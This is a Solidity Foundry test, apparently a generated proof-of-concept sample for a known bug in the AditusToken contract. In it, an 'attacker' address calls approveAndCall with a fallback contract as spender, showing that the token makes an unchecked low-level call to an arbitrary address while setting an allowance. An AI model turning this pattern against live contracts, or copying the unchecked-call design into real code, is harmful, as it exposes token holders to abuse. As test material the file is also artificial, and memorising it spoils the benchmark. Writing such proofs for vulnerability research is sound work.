// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0x8810c63470d38639954c6b41aac545848c46484a
// Bug: approveAndCall sets allowance then does an unchecked low-level call to a caller-chosen spender with extraData.
// Test: attacker calls approveAndCall targeting a fallback contract; call succeeds and allowance is set.
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;
import "forge-std/Test.sol";
contract FallbackSpender {
    uint256 public hits;
    fallback() external payable { hits += 1; }
    receive() external payable { hits += 1; }
}
contract AditusToken_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address t;
    function setUp() public {
        vm.prank(deployer);
        t = deployCode("AditusToken.sol:AditusToken");
    }
    function test_approveAndCall_callsSpenderAndSetsAllowance() public {
        FallbackSpender m = new FallbackSpender();
        vm.prank(attacker);
        (bool ok,) = t.call(abi.encodeWithSignature("approveAndCall(address,uint256,bytes)", address(m), uint256(123), bytes(hex"deadbeef")));
        assertTrue(ok, "approveAndCall must succeed");
        assertGt(m.hits(), 0, "spender received a call");
        (bool ok2, bytes memory r) = t.staticcall(abi.encodeWithSignature("allowance(address,address)", attacker, address(m)));
        require(ok2);
        assertEq(abi.decode(r,(uint256)), 123);
    }
}
